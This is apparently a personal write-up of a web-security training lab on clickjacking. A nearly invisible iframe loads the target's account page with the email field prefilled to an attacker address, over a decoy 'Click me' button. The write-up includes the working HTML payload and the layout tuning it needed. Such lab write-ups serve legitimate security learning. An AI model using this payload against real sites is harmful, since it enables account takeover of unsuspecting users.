# Lab 2 — Clickjacking: Clickjacking with form input data prefilled from a URL parameter

**Level:** Apprentice | **Status:** Solved

## The new wrinkle

`/my-account`'s Email field prefills directly from a `?email=` URL query parameter — confirmed by navigating to `/my-account?email=test@test.com` and seeing the field already populated. That means the attacker doesn't need any JavaScript to set the form value, just the right query string on the iframe's `src`.

The lab's own note: the simulated victim uses Chrome, so the exploit was built and tested in Chrome rather than Firefox.

## Exploit

```html
<style>
  iframe { position:relative; width:500px; height:700px; opacity:0.0001; z-index:2; }
  div    { position:absolute; top:490px; left:60px; z-index:1; }
</style>
<div>Click me</div>
<iframe src="https://TARGET-LAB-ID.web-security-academy.net/my-account?email=hacker@attacker-website.com"></iframe>
```

Same overlay structure as [Lab 1](./lab-01.md), decoy retargeted at "Update email" instead of "Delete account".

## Alignment

First attempt reused Lab 1's `top: 450px` coordinate — landed on the Email input field itself, not the button below it. This page has one extra line of text ("Your email is: ...") compared to Lab 1's layout, shifting everything down. Visually re-checked with `opacity: 0.5`, nudged to `top: 490px`, solved.

## Lesson

A coordinate that worked on a previous lab's version of a page is only ever a *starting guess*, not a value to reuse blindly — small layout differences between pages shift everything. Always re-check visually before trusting a carried-over position. Also: a lab's note about which browser the simulated victim uses matters and should be followed when building/testing, not just at delivery time.

---

[← Lab 1](./lab-01.md) · [All Clickjacking labs](./README.md) · [Lab 3 →](./lab-03.md)
